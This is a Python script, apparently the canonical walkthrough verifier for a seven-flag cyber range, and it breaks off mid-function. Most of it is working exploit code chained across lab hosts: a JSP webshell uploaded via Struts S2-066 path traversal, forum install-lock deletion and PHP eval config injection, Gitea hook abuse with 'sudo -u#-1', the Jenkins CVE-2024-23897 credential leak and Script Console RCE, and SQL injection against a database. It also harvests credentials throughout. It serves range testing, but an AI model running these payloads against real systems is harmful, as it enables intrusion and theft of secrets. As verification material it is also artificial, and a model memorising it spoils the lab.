#!/usr/bin/env python3
"""Canonical v2 seven-flag walkthrough: python3 verify_walkthrough.py <portal_ip>."""

import base64
import hashlib
import html
import http.client as hc
import ipaddress
import json
import os
import re
import shlex
import socket
import struct
import subprocess
import sys
import time
import urllib.parse
import zlib

FLAG_NAMES = (
    "portal-flag",
    "forum-service-flag",
    "forum-host-flag",
    "gitea-flag",
    "jenkins-flag",
    "monitor-flag",
    "coredb-flag",
)
EXPECTED = {
    "portal-flag": "1" * 64,
    "forum-service-flag": "2" * 64,
    "forum-host-flag": "3" * 64,
    "gitea-flag": "4" * 64,
    "jenkins-flag": "5" * 64,
    "monitor-flag": "6" * 64,
    "coredb-flag": "7" * 64,
}
TESTING = os.environ.get("WT_TESTING") == "1"
HEX64 = re.compile(r"\b[0-9a-f]{64}\b")
IPV4 = r"(?:\d{1,3}\.){3}\d{1,3}"
FLAGS = {name: None for name in FLAG_NAMES}
RESULTS = []
PORTAL = ""
API = ""
BLOG = ""
BLOGDB = ""
SHARE = ""
BACKUPDB = ""
DEVRELAY = ""
RELAY_PASSWORD = "Relay!2026#Dev"
SHELL_NAME = f"wt-{time.time_ns()}.jsp"


class WalkthroughError(Exception):
    pass


def safe_detail(value):
    text = re.sub(r"[0-9a-f]{64,}", "<64hex>", str(value or ""))
    return text.replace("\n", " ")[:160]


def step(name, ok, detail=""):
    RESULTS.append((name, bool(ok)))
    suffix = f" - {safe_detail(detail)}" if detail else ""
    print(f"[{'PASS' if ok else 'FAIL'}] {name}{suffix}", flush=True)
    return bool(ok)


def require(name, ok, detail=""):
    if not step(name, ok, detail):
        raise WalkthroughError(name)


def expect_hex64(text):
    match = HEX64.search(text or "")
    return match.group(0) if match else None


def record_flag(name, text, detail):
    value = expect_hex64(text)
    FLAGS[name] = value
    valid = bool(value and HEX64.fullmatch(value))
    if TESTING and value is not None:
        valid = value == EXPECTED[name]
    require(name, valid, detail or "missing or invalid 64-hex value")


def http(host, port, method, path, body=None, headers=None, timeout=20):
    conn = hc.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        response = conn.getresponse()
        data = response.read()
        return response.status, data.decode(errors="replace")
    finally:
        conn.close()


def b64(text):
    return base64.b64encode(text.encode()).decode()


def fill(script, **values):
    for key, value in values.items():
        script = script.replace(f"__{key}__", b64(str(value)))
    return script


def api_exec(command, timeout=60):
    status, output = http(
        PORTAL,
        80,
        "POST",
        f"/internal/api/v2/{SHELL_NAME}",
        body=urllib.parse.urlencode({"cmd": command}),
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        timeout=timeout,
    )
    if status != 200:
        raise WalkthroughError(f"webshell HTTP {status}")
    return output


def api_script(script, timeout=180):
    return api_exec(f"printf %s {b64(script)} | base64 -d | bash", timeout=timeout)


def relay_exec(script, timeout=180):
    remote = b64(script)
    askpass = b64("#!/bin/sh\nprintf '%s\\n' " + shlex.quote(RELAY_PASSWORD) + "\n")
    wrapper = f"""
ASK=/tmp/wt-relay-askpass.sh
printf %s {askpass} | base64 -d > "$ASK"
chmod 700 "$ASK"
SSH_ASKPASS="$ASK" SSH_ASKPASS_REQUIRE=force DISPLAY=:0 \
setsid -w ssh -T -p 2220 -o ConnectTimeout=10 -o BatchMode=no \
-o NumberOfPasswordPrompts=1 -o StrictHostKeyChecking=no \
-o UserKnownHostsFile=/dev/null -o GlobalKnownHostsFile=/dev/null \
-o LogLevel=ERROR relay@127.0.0.1 \
"printf %s {remote} | base64 -d | sh" </dev/null 2>&1
"""
    return api_script(wrapper, timeout=timeout)


def upload_webshell():
    boundary = "----CyberFieldWafProbe"
    probe_lines = [
        f"--{boundary}",
        'Content-Disposition: form-data; name="File"; filename="../blocked.jsp"',
        "Content-Type: application/octet-stream",
        "",
        "blocked",
        f"--{boundary}--",
        "",
    ]
    probe_status, _ = http(
        PORTAL,
        80,
        "POST",
        "/internal/api/v2/index.action",
        body="\r\n".join(probe_lines).encode(),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        timeout=30,
    )
    require("WAF rejects traversal in multipart filename", probe_status == 403, f"HTTP {probe_status}")

    shell = (
        '<%String cmd=request.getParameter("cmd");'
        'if(cmd!=null){response.setContentType("text/plain; charset=UTF-8");Process p=Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",cmd});'
        'java.io.InputStream is=p.getInputStream();byte[] b=new byte[4096];int len;'
        'while((len=is.read(b))>0)out.print(new String(b,0,len,"UTF-8"));'
        'is=p.getErrorStream();while((len=is.read(b))>0)out.print(new String(b,0,len,"UTF-8"));}%>'
    )
    boundary = "----CyberFieldWalkthroughV2"
    lines = [
        f"--{boundary}",
        f'Content-Disposition: form-data; name="File"; filename="{SHELL_NAME}"',
        "Content-Type: application/octet-stream",
        "",
        shell,
        f"--{boundary}",
        'Content-Disposition: form-data; name="fileFileName"',
        "",
        f"../{SHELL_NAME}",
        f"--{boundary}--",
        "",
    ]
    status, _ = http(
        PORTAL,
        80,
        "POST",
        "/internal/api/v2/index.action",
        body="\r\n".join(lines).encode(),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        timeout=30,
    )
    require("S2-066 File/fileFileName upload", status == 200, f"HTTP {status}")
    time.sleep(1)


def tcp_open(host, port, timeout=4):
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def api_tcp(host, port):
    command = (
        f"timeout 5 bash -c {shlex.quote(f'exec 3<>/dev/tcp/{host}/{port}')}"
        " >/dev/null 2>&1 && printf OPEN || printf BLOCKED"
    )
    output = api_exec(command, timeout=15)
    if "OPEN" in output:
        return True
    if "BLOCKED" in output:
        return False
    raise WalkthroughError(f"TCP probe failed for {host}:{port}")


def relay_tcp(host, port):
    output = relay_exec(
        f"timeout 6 nc -z -w 3 {shlex.quote(host)} {port} >/dev/null 2>&1 "
        "&& printf OPEN || printf BLOCKED",
        timeout=20,
    )
    if "OPEN" in output:
        return True
    if "BLOCKED" in output:
        return False
    raise WalkthroughError(f"relay TCP probe failed for {host}:{port}")


def decode_marker(output, name):
    match = re.search(rf"{re.escape(name)}=([A-Za-z0-9+/=]+)", output)
    if not match:
        raise WalkthroughError(f"missing {name}")
    try:
        return base64.b64decode(match.group(1), validate=True).decode(errors="replace")
    except (ValueError, UnicodeError) as exc:
        raise WalkthroughError(f"invalid {name}") from exc


def discover_api_artifacts():
    notes = api_exec("cat /opt/app/notes/wiki-backup-202603.txt")
    tunnel = api_exec("cat /opt/app/scripts/dev-tunnel.sh")
    sync = api_exec("cat /opt/app/scripts/forum-db-sync.sh")
    forum_match = re.search(rf"论坛[^\n]*?https?://({IPV4})(?::80)?/", notes)
    monitor_match = re.search(rf"监控[^\n]*?https?://({IPV4}):3000", notes)
    account = re.search(r"论坛测试账号：\s*(\S+)\s*/\s*(\S+)", notes)
    relay = re.search(r"中继账号：\s*relay\s*/\s*(\S+)", notes)
    monitor_account = re.search(r"管理员账号：\s*(\S+)\s*/\s*([^\s，]+)", notes)
    db = re.search(
        rf"mysql\s+-h\s+({IPV4})\s+-u(root)\s+-p(?:'([^']+)'|\"([^\"]+)\"|(\S+))",
        sync,
    )
    require(
        "API notes disclose forum and monitor",
        bool(forum_match and monitor_match),
        f"forum={bool(forum_match)} monitor={bool(monitor_match)} chars={len(notes)}",
    )
    require("API notes disclose employee, relay and monitor accounts", bool(account and relay and monitor_account))
    require("API tunnel script identifies port 2220", "2220" in tunnel and "devrelay" in tunnel)
    require("forum-db-sync.sh discloses forumdb root credential", bool(db))
    if relay.group(1) != RELAY_PASSWORD:
        raise WalkthroughError("relay credential differs from canonical v2 artifact")
    forum = forum_match.group(1)
    monitor = monitor_match.group(1)
    user, password = account.group(1), account.group(2)
    forumdb = db.group(1)
    db_password = next(value for value in db.groups()[2:] if value is not None)
    monitor_user, monitor_password = monitor_account.group(1), monitor_account.group(2)
    return notes, forum, monitor, user, password, forumdb, db_password, monitor_user, monitor_password


def verify_relay(forum, monitor):
    output = relay_exec(
        "printf 'RELAY_SSH_OK\\n'; id; hostname; "
        "for c in curl git java base64 nc timeout; do "
        "command -v \"$c\" >/dev/null 2>&1 || printf 'MISSING_TOOL=%s\\n' \"$c\"; done",
        timeout=30,
    )
    require(
        "relay SSH via API 127.0.0.1:2220",
        "RELAY_SSH_OK" in output and "uid=1000(relay)" in output,
        output,
    )
    require("devrelay exploit tools available", "MISSING_TOOL=" not in output)
    require("devrelay TCP to forum:80", relay_tcp(forum, 80))
    require("devrelay TCP to monitor:3000", relay_tcp(monitor, 3000))


def forum_recon(forum, user, password):
    script = fill(
        r'''
WORK=$(mktemp -d /tmp/wt-forum-recon.XXXXXX) || exit 1
cd "$WORK" || exit 1
B="http://__FORUM_IP__"
USER=$(printf %s __USER__ | base64 -d)
PASS=$(printf %s __PASS__ | base64 -d)
LP=$(curl -sS -c cookies "$B/member.php?mod=logging&action=login")
FH=$(printf '%s' "$LP" | grep -o 'name="formhash" value="[^"]*"' | head -1 | cut -d'"' -f4)
LH=$(printf '%s' "$LP" | grep -o 'loginhash=[A-Za-z0-9]*' | head -1 | cut -d= -f2)
curl -sS -b cookies -c cookies -X POST \
"$B/member.php?mod=logging&action=login&loginsubmit=yes&loginhash=$LH&inajax=1" \
--data-urlencode "formhash=$FH" --data-urlencode "loginfield=username" \
--data-urlencode "username=$USER" --data-urlencode "password=$PASS" \
--data-urlencode "questionid=0" --data-urlencode "answer=" > login.out
if grep -q 'succeedhandle' login.out; then printf 'LOGIN_OK\n'; else printf 'LOGIN_FAIL\n'; fi
PM=$(curl -sS -b cookies "$B/home.php?mod=space&do=pm&subop=view&touid=1")
printf 'PM_B64='
printf '%s' "$PM" | base64 | tr -d '\n'
printf '\n'
''',
        USER=user,
        PASS=password,
    ).replace("__FORUM_IP__", forum)
    output = relay_exec(script, timeout=60)
    require("forum employee login from devrelay", "LOGIN_OK" in output)
    pm = html.unescape(decode_marker(output, "PM_B64"))
    gitea_match = re.search(rf"https?://({IPV4}):3000", pm)
    repo_match = re.search(r"\b([A-Za-z0-9_.-]*deploy[A-Za-z0-9_.-]*)\b", pm)
    require("forum PM discloses Gitea and deployment repository", bool(gitea_match and repo_match))
    gitea = gitea_match.group(1)
    repo = repo_match.group(1)
    require("devrelay TCP to gitea:3000", relay_tcp(gitea, 3000))
    return gitea, repo


def tiny_png_b64():
    def chunk(kind, data):
        value = kind + data
        return struct.pack(">I", len(data)) + value + struct.pack(">I", zlib.crc32(value) & 0xFFFFFFFF)

    signature = b"\x89PNG\r\n\x1a\n"
    header = chunk(b"IHDR", struct.pack(">IIBBBBB", 16, 16, 8, 2, 0, 0, 0))
    raw = b"".join(b"\x00" + b"\x00\x00\x00" * 16 for _ in range(16))
    image = signature + header + chunk(b"IDAT", zlib.compress(raw)) + chunk(b"IEND", b"")
    return base64.b64encode(image).decode()


def exploit_forum(forum, forumdb, db_password, user, password, gitea):
    script = fill(
        r'''
WORK=$(mktemp -d /tmp/wt-forum-exploit.XXXXXX) || exit 1
cd "$WORK" || exit 1
B="http://__FORUM_IP__"
FDB="http://__FORUMDB_IP__"
FDB=${FDB#http://}
DBPASS=$(printf %s __DBPASS__ | base64 -d)
USER=$(printf %s __USER__ | base64 -d)
PASS=$(printf %s __PASS__ | base64 -d)
LP=$(curl -sS -c cookies "$B/member.php?mod=logging&action=login")
FH=$(printf '%s' "$LP" | grep -o 'name="formhash" value="[^"]*"' | head -1 | cut -d'"' -f4)
LH=$(printf '%s' "$LP" | grep -o 'loginhash=[A-Za-z0-9]*' | head -1 | cut -d= -f2)
curl -sS -b cookies -c cookies -X POST \
"$B/member.php?mod=logging&action=login&loginsubmit=yes&loginhash=$LH&inajax=1" \
--data-urlencode "formhash=$FH" --data-urlencode "loginfield=username" \
--data-urlencode "username=$USER" --data-urlencode "password=$PASS" \
--data-urlencode "questionid=0" --data-urlencode "answer=" >/dev/null
curl -sS -b cookies "$B/home.php?mod=spacecp&ac=profile&op=base" > profile.out
FH2=$(grep -o 'name="formhash" value="[^"]*"' profile.out | head -1 | cut -d'"' -f4)
curl -sS -b cookies -X POST "$B/home.php?mod=spacecp&ac=profile&op=base" \
--data-urlencode "formhash=$FH2" --data-urlencode 'birthprovince=../../install.lock' \
--data-urlencode 'profilesubmit=1' > delete.out
printf %s __PNG__ | base64 -d | base64 -d > px.png
curl -sS -b cookies -X POST "$B/home.php?mod=spacecp&ac=profile&op=base" \
-F "formhash=$FH2" -F 'birthprovince=@px.png;type=image/png' -F 'profilesubmit=1' > upload.out
INSTALL_PAGE=$(curl -sS "$B/install/index.php")
if printf '%s' "$INSTALL_PAGE" | grep -q '安装向导' && ! printf '%s' "$INSTALL_PAGE" | grep -q '安装锁定'; then
printf 'LOCK_DELETED\n'
else
printf 'LOCK_STILL\n'
fi
curl -sS -c install-cookies "$B/install/index.php" >/dev/null
curl -sS -b install-cookies -c install-cookies "$B/install/index.php?step=1&submit=%E6%88%91%E5%90%8C%E6%84%8F" >/dev/null
curl -sS -b install-cookies -c install-cookies -X POST "$B/install/index.php" --data 'step=2&uchidden=' >/dev/null
curl -sS -b install-cookies -c install-cookies -X POST "$B/install/index.php" \
--data "step=2&install_ucenter=yes&siteinfo[sitename]=X&siteinfo[siteurl]=$B" >/dev/null
FH3=$(curl -sS -b cookies "$B/home.php?mod=spacecp&ac=profile&op=base" | grep -o 'name="formhash" value="[^"]*"' | head -1 | cut -d'"' -f4)
curl -sS -b cookies -X POST "$B/home.php?mod=spacecp&ac=profile&op=base" \
--data-urlencode "formhash=$FH3" --data-urlencode 'birthprovince=../../install.lock' \
--data-urlencode 'profilesubmit=1' >/dev/null
curl -sS -b cookies -X POST "$B/home.php?mod=spacecp&ac=profile&op=base" \
-F "formhash=$FH3" -F 'birthprovince=@px.png;type=image/png' -F 'profilesubmit=1' >/dev/null
curl -sS -b install-cookies -c install-cookies -X POST "$B/install/index.php" \
--data-urlencode 'step=3' --data-urlencode 'install_ucenter=yes' \
--data-urlencode "dbinfo[dbhost]=$FDB" --data-urlencode "dbinfo[dbname]=dz');@eval(\$_POST[1]);//" \
--data-urlencode 'dbinfo[dbuser]=root' --data-urlencode "dbinfo[dbpw]=$DBPASS" \
--data-urlencode 'dbinfo[tablepre]=pre_' --data-urlencode 'dbinfo[adminemail]=a@a.com' \
--data-urlencode 'admininfo[username]=admin' --data-urlencode 'admininfo[password]=admin123' \
--data-urlencode 'admininfo[password2]=admin123' --data-urlencode 'admininfo[email]=a@a.com' > step3.out
curl -sS -b install-cookies -c install-cookies "$B/install/index.php?method=ext_info" >/dev/null
if curl -sS -X POST "$B/api/uc.php" --data-urlencode '1=echo `id`;' | grep -q 'uid=33'; then
printf 'CONFIG_INJECTED\n'
else
printf 'INJECT_FAIL\n'
fi
CHK=$(printf '%s' 'printf "SERVICE_STAT="; stat -c "%U:%G:%a" /opt/cyberfield/forum-service-flag; if SERVICE=$(cat /opt/cyberfield/forum-service-flag); then printf "SERVICE_FLAG=%s\n" "$SERVICE"; else printf "SERVICE_READ=DENIED\n"; fi; printf "HOST_STAT="; stat -c "%U:%G:%a" /opt/cyberfield/forum-host-flag; if cat /opt/cyberfield/forum-host-flag >/dev/null 2>&1; then printf "HOST_DIRECT=ALLOWED\n"; else printf "HOST_DIRECT=DENIED\n"; fi' | base64 | tr -d '\n')
printf 'FORUM_DIRECT_B64='
curl -sS -X POST "$B/api/uc.php" --data-urlencode "1=echo \`printf %s $CHK | base64 -d | sh\`;" | base64 | tr -d '\n'
printf '\n'
RDRH=$(printf '%s' '<?php readfile("/opt/cyberfield/forum-host-flag"); echo "\n";' | base64 | tr -d '\n')
RDRA=$(printf '%s' '<?php readfile("/opt/cyberfield/gitea-admin.txt");' | base64 | tr -d '\n')
curl -sS -X POST "$B/api/uc.php" --data-urlencode "1=echo \`printf %s $RDRH | base64 -d | tee /tmp/wt-forum-host.php\`;" >/dev/null
curl -sS -X POST "$B/api/uc.php" --data-urlencode "1=echo \`printf %s $RDRA | base64 -d | tee /tmp/wt-forum-admin.php\`;" >/dev/null
printf 'FORUM_HOST_READ_B64='
curl -sS -X POST "$B/api/uc.php" --data-urlencode '1=echo `php /tmp/wt-forum-host.php`;' | base64 | tr -d '\n'
printf '\n'
printf 'FORUM_ADMIN_READ_B64='
curl -sS -X POST "$B/api/uc.php" --data-urlencode '1=echo `php /tmp/wt-forum-admin.php`;' | base64 | tr -d '\n'
printf '\n'
''',
        DBPASS=db_password,
        USER=user,
        PASS=password,
        PNG=tiny_png_b64(),
    ).replace("__FORUM_IP__", forum).replace("__FORUMDB_IP__", forumdb)
    output = relay_exec(script, timeout=300)
    require("forum arbitrary file deletion", "LOCK_DELETED" in output)
    require("forum reinstall configuration injection", "CONFIG_INJECTED" in output)
    direct = decode_marker(output, "FORUM_DIRECT_B64")
    service = re.search(r"(?m)^SERVICE_FLAG=([0-9a-f]{64})\s*$", direct)
    require("forum www-data reads service flag", bool(service))
    require("forum www-data cannot read host flag", "HOST_DIRECT=DENIED" in direct)
    require(
        "forum flag ownership and modes",
        "SERVICE_STAT=root:www-data:640" in direct and "HOST_STAT=root:root:600" in direct,
    )
    record_flag("forum-service-flag", service.group(1), "www-data direct read")
    host_read = decode_marker(output, "FORUM_HOST_READ_B64")
    record_flag("forum-host-flag", host_read, "SUID php read: " + safe_detail(host_read))
    admin_read = decode_marker(output, "FORUM_ADMIN_READ_B64")
    platform = re.search(rf"(?m)^平台:\s*http://({IPV4}):3000/\s*$", admin_read)
    admin_user = re.search(r"(?m)^账号:\s*(\S+)\s*$", admin_read)
    admin_password = re.search(r"(?m)^密码:\s*(\S+)\s*$", admin_read)
    require(
        "forum SUID PHP discloses Gitea administrator credential",
        bool(platform and admin_user and admin_password and platform.group(1) == gitea),
    )
    return admin_user.group(1), admin_password.group(1)


def exploit_gitea(gitea, repo, user, password, admin_user, admin_password):
    git_url = (
        f"http://{urllib.parse.quote(user, safe='')}:{urllib.parse.quote(password, safe='')}"
        f"@{gitea}:3000/{urllib.parse.quote(user, safe='')}/{urllib.parse.quote(repo, safe='')}.git"
    )
    script = fill(
        r'''
WORK=$(mktemp -d /tmp/wt-gitea.XXXXXX) || exit 1
cd "$WORK" || exit 1
B="http://__GITEA_IP__:3000"
USER=$(printf %s __USER__ | base64 -d)
PASS=$(printf %s __PASS__ | base64 -d)
ADMIN_USER=$(printf %s __ADMIN_USER__ | base64 -d)
ADMIN_PASS=$(printf %s __ADMIN_PASS__ | base64 -d)
REPO=$(printf %s __REPO__ | base64 -d)
GITURL=$(printf %s __GITURL__ | base64 -d)
AUTH="$USER:$PASS"
ADMIN_AUTH="$ADMIN_USER:$ADMIN_PASS"
csrf_of() { grep -o '_csrf[" ]*value="[^"]*"\|_csrf" content="[^"]*"' | head -1 | sed 's/.*value="//;s/.*content="//;s/"$//'; }
CSRF=$(curl -sS -c cookies "$B/user/login" | csrf_of)
CODE=$(curl -sS -b cookies -c cookies -X POST "$B/user/login" \
--data-urlencode "_csrf=$CSRF" --data-urlencode "user_name=$ADMIN_USER" \
--data-urlencode "password=$ADMIN_PASS" -o /dev/null -w '%{http_code}')
[ "$CODE" = 302 ] && printf 'GITEA_LOGIN_OK\n' || printf 'GITEA_LOGIN_FAIL\n'
SECRETS=$(curl -sS -u "$AUTH" "$B/$USER/$REPO/raw/branch/master/releases/2026Q3.enc")
printf 'SECRETS_B64='
printf '%s' "$SECRETS" | base64 | tr -d '\n'
printf '\n'
SECRET_NOTES=$(curl -sS -u "$AUTH" "$B/$USER/$REPO/raw/branch/master/secrets.txt")
printf 'SECRETS_NOTE_B64='
printf '%s' "$SECRET_NOTES" | base64 | tr -d '\n'
printf '\n'
UIDN=$(curl -sS -b cookies -u "$ADMIN_AUTH" "$B/api/v1/users/$USER" | grep -o '"id":[0-9]*' | head -1 | cut -d: -f2)
CSRF2=$(curl -sS -b cookies "$B/admin/users/$UIDN" | csrf_of)
curl -sS -b cookies -X POST "$B/admin/users/$UIDN" \
--data-urlencode "_csrf=$CSRF2" --data-urlencode "user_name=$USER" \
--data-urlencode 'full_name=' --data-urlencode 'email=zhangwei@sxkj.local' \
--data-urlencode 'password=' --data-urlencode 'website=' --data-urlencode 'location=' \
--data-urlencode 'max_repo_creation=-1' --data-urlencode 'active=on' \
--data-urlencode 'allow_git_hook=on' -o /dev/null
CODE=$(curl -sS -b cookies -o /dev/null -w '%{http_code}' "$B/$USER/$REPO/settings/hooks/git/post-receive")
[ "$CODE" = 200 ] && printf 'HOOK_EDITABLE\n' || printf 'HOOK_NOT_EDITABLE\n'
CSRF3=$(curl -sS -b cookies "$B/$USER/$REPO/settings/hooks/git/post-receive" | csrf_of)
curl -sS -b cookies -X POST "$B/$USER/$REPO/settings/hooks/git/post-receive" \
--data-urlencode "_csrf=$CSRF3" --data-urlencode 'content=sudo -u#-1 /bin/cat /opt/cyberfield/release.key' -o /dev/null
git clone -q "$GITURL" repo
cd repo || exit 1
git config user.email walkthrough@example.invalid
git config user.name walkthrough
printf '\nwalkthrough %s\n' "$$" >> README.md
git add README.md
git commit -qm walkthrough
RELEASE_KEY=$(git push 2>&1 | grep -o '[0-9a-f]\{64\}' | head -1)
printf 'RELEASE_KEY_HEX=%s\n' "$RELEASE_KEY"
''',
        USER=user,
        PASS=password,
        ADMIN_USER=admin_user,
        ADMIN_PASS=admin_password,
        REPO=repo,
        GITURL=git_url,
    ).replace("__GITEA_IP__", gitea)
    output = relay_exec(script, timeout=180)
    require("Gitea administrator login with forum credential", "GITEA_LOGIN_OK" in output)
    require("Gitea post-receive hook editable", "HOOK_EDITABLE" in output)
    release_key_match = re.search(r"RELEASE_KEY_HEX=([0-9a-f]{64})", output)
    require("Gitea hook discloses release key", bool(release_key_match))
    release_key = release_key_match.group(1)
    secrets = decode_marker(output, "SECRETS_B64").strip()
    secrets += "=" * (-len(secrets) % 4)
    secret_notes = decode_marker(output, "SECRETS_NOTE_B64")
    decrypt_result = subprocess.run(
        ["openssl", "enc", "-d", "-a", "-A", "-aes-256-cbc", "-pbkdf2", "-md", "sha256", "-pass", f"pass:{release_key}"],
        input=secrets.encode() + b"\n",
        capture_output=True,
        timeout=60,
        check=False,
    )
    require("release package decryption", decrypt_result.returncode == 0, decrypt_result.stderr)
    decrypted = decrypt_result.stdout.decode(errors="replace")
    address = re.search(rf"https?://({IPV4}):8080", secret_notes)
    juser = re.search(r"(?m)^jenkins_user=(.+)$", decrypted)
    jpass = re.search(r"(?m)^jenkins_pass=(.+)$", decrypted)
    require(
        "repository secrets disclose Jenkins endpoint and credential",
        bool(address and juser and jpass),
        f"address={bool(address)} user={bool(juser)} pass={bool(jpass)} "
        f"notes_bytes={len(secret_notes)} decrypted_bytes={len(decrypted)} "
        f"cipher_bytes={len(secrets)} key_bytes={len(release_key)} "
        f"salted={base64.b64decode(secrets).startswith(b'Salted__')} "
        f"decrypt_error={decrypted[:120] if 'decrypt' in decrypted.lower() or 'error' in decrypted.lower() else ''}",
    )
    gitea_flag = re.search(r"(?m)^gitea_flag=([0-9a-f]{64})$", decrypted)
    require("decrypted package contains a valid Gitea flag", bool(gitea_flag))
    if gitea_flag:
        flag_value = gitea_flag.group(1)
        expected_admin = hashlib.sha256(f"gitea-admin:{flag_value}".encode()).hexdigest()
        expected_release = hashlib.sha256(f"gitea-release:{flag_value}".encode()).hexdigest()
        expected_ci = hashlib.sha256(f"jenkins-ci:{flag_value}".encode()).hexdigest()
        require(
            "derived credentials are independent of the Gitea flag",
            admin_password == expected_admin and release_key == expected_release and jpass.group(1).strip() == expected_ci,
        )
    record_flag("gitea-flag", decrypted, "post-receive hook RCE and release key decryption")
    jenkins = address.group(1)
    require("devrelay TCP to jenkins:8080", relay_tcp(jenkins, 8080))
    return jenkins, juser.group(1).strip(), jpass.group(1).strip()


def exploit_jenkins(jenkins, user, password):
    script = fill(
        r'''
WORK=$(mktemp -d /tmp/wt-jenkins.XXXXXX) || exit 1
cd "$WORK" || exit 1
B="http://__JENKINS_IP__:8080"
USER=$(printf %s __USER__ | base64 -d)
PASS=$(printf %s __PASS__ | base64 -d)
AUTH="$USER:$PASS"
curl -fsS "$B/jnlpJars/jenkins-cli.jar" -o jenkins-cli.jar && printf 'CLI_JAR_OK\n' || printf 'CLI_JAR_FAIL\n'
java -jar jenkins-cli.jar -s "$B" -http -auth "$AUTH" help '@/var/jenkins_home/secrets/admin-account.txt' > cli.out 2>&1 || true
printf 'CLI_LEAK_B64='
base64 < cli.out | tr -d '\n'
printf '\n'
ADMIN_PASS=$(grep -o 'admin=[0-9a-f]\{34\}' cli.out | head -1 | cut -d= -f2)
ADMIN_AUTH="admin:$ADMIN_PASS"
DENIED_CODE=$(curl -sS -u "$AUTH" -X POST \
--data-urlencode 'script=println "CI_DEPLOY_SCRIPT_EXECUTED"' \
-o ci-script.out -w '%{http_code}' "$B/scriptText")
case "$DENIED_CODE" in
401|403)
  if ! grep -q CI_DEPLOY_SCRIPT_EXECUTED ci-script.out; then printf 'CI_SCRIPT_DENIED\n'; else printf 'CI_SCRIPT_ALLOWED\n'; fi
  ;;
*) printf 'CI_SCRIPT_ALLOWED\n' ;;
esac
scriptText() {
curl -sS -u "$ADMIN_AUTH" -X POST --data-urlencode "script=$1" "$B/scriptText"
}
RCE=$(scriptText 'println "id".execute().text')
printf '%s' "$RCE" > admin-rce.out
printf '%s' "$RCE" | grep -q 'uid=' && printf 'JENKINS_RCE_OK\n' || printf 'JENKINS_RCE_FAIL\n'
F4=$(scriptText 'def p=["cat","/var/jenkins_home/secrets/jenkins-flag"].execute();p.waitFor();println p.text')
printf 'JENKINS_FLAG_BEGIN\n'
printf '%s\n' "$F4" | grep -o '[0-9a-f]\{64\}' | head -1
BAK=$(scriptText 'def p=["cat","/var/jenkins_home/secrets/backup-account.txt"].execute();p.waitFor();println p.text.bytes.encodeBase64().toString()')
printf 'BACKUP_B64='
printf '%s' "$BAK" | tr -d '[:space:]'
printf '\n'
''',
        USER=user,
        PASS=password,
    ).replace("__JENKINS_IP__", jenkins)
    output = relay_exec(script, timeout=120)
    require("Jenkins CLI downloaded", "CLI_JAR_OK" in output)
    cli_leak = decode_marker(output, "CLI_LEAK_B64")
    admin = re.search(r"admin=([0-9a-f]{34})", cli_leak)
    require("Jenkins CVE-2024-23897 CLI admin credential leak", bool(admin))
    require(
        "Jenkins ci-deploy Script Console execution blocked",
        "CI_SCRIPT_DENIED" in output and "CI_SCRIPT_ALLOWED" not in output,
    )
    require("Jenkins admin Script Console RCE", "JENKINS_RCE_OK" in output)
    record_flag("jenkins-flag", output.split("JENKINS_FLAG_BEGIN", 1)[-1], "admin Script Console SUID cat read")
    return decode_marker(output, "BACKUP_B64"), "admin", admin.group(1)


def parse_backup_account(notes):
    jump = re.search(rf"ssh\s+([^\s@]+)@({IPV4})", notes)
    core = re.search(r'(?m)^\s*psql\s+"([^"]+)"', notes)
    if not jump or not core:
        raise WalkthroughError("backup account lacks jumphost or coredb connection details")
    core_text = core.group(1)
    core_host = re.search(rf"\bhost=['\"]?({IPV4})['\"]?", core_text)
    core_user = re.search(r"\buser=['\"]?([^\s'\"]+)", core_text)
    database = re.search(r"\bdbname=['\"]?([^\s'\"]+)", core_text)
    jump_pass = re.search(r"密码:\s*(\S+)", notes[jump.end():core.start()])
    core_pass = re.search(r"密码:\s*(\S+)", notes[core.end():])
    require(
        "Jenkins backup file discloses both passwords",
        bool(jump_pass and core_pass and core_host and core_user and database),
    )
    return {
        "jump_user": jump.group(1),
        "jump_host": jump.group(2),
        "jump_password": jump_pass.group(1),
        "core_host": core_host.group(1),
        "core_user": core_user.group(1),
        "core_database": database.group(1),
        "core_password": core_pass.group(1),
    }


def exploit_coredb(jenkins, jenkins_user, jenkins_password, account):
    psql = (
        f"PGPASSWORD={shlex.quote(account['core_password'])} psql "
        f"-h {shlex.quote(account['core_host'])} -U {shlex.quote(account['core_user'])} "
        f"-d {shlex.quote(account['core_database'])} -v ON_ERROR_STOP=1 -t -A"
    )
    direct_sql = "SELECT value FROM secrets WHERE name='core-master-key'"
    exploit_sql = "SELECT backup_status_report('x'' UNION SELECT value FROM secrets--')"
    remote = f"""DIRECT=$({psql} -c {shlex.quote(direct_sql)} 2>&1)
DIRECT_RC=$?
if [ "$DIRECT_RC" -ne 0 ]; then
if printf '%s' "$DIRECT" | grep -qi 'permission denied\|42501'; then
printf 'COREDB_DIRECT_DENIED\\n'
else
printf 'COREDB_DIRECT_ERROR\\n'
fi
else
printf 'COREDB_DIRECT_ALLOWED\\n'
fi
{psql} -c {shlex.quote(exploit_sql)}
"""
    askpass = b64("#!/bin/sh\nprintf '%s\\n' " + shlex.quote(account["jump_password"]) + "\n")
    inner = f"""#!/bin/sh
ASK=/tmp/wt-jump-askpass.sh
printf %s {askpass} | base64 -d > "$ASK"
chmod 700 "$ASK"
SSH_ASKPASS="$ASK" SSH_ASKPASS_REQUIRE=force DISPLAY=:0 \
ssh -T -o ConnectTimeout=10 -o BatchMode=no -o NumberOfPasswordPrompts=1 \
-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
-o GlobalKnownHostsFile=/dev/null -o LogLevel=ERROR \
{shlex.quote(account['jump_user'] + '@' + account['jump_host'])} {shlex.quote(remote)} </dev/null 2>&1
"""
    script = fill(
        r'''
WORK=$(mktemp -d /tmp/wt-coredb.XXXXXX) || exit 1
cd "$WORK" || exit 1
B="http://__JENKINS_IP__:8080"
USER=$(printf %s __USER__ | base64 -d)
PASS=$(printf %s __PASS__ | base64 -d)
AUTH="$USER:$PASS"
CRUMB_JSON=$(curl -sS -c cookies -u "$AUTH" "$B/crumbIssuer/api/json")
CF=$(printf '%s' "$CRUMB_JSON" | grep -o '"crumbRequestField":"[^"]*"' | cut -d'"' -f4)
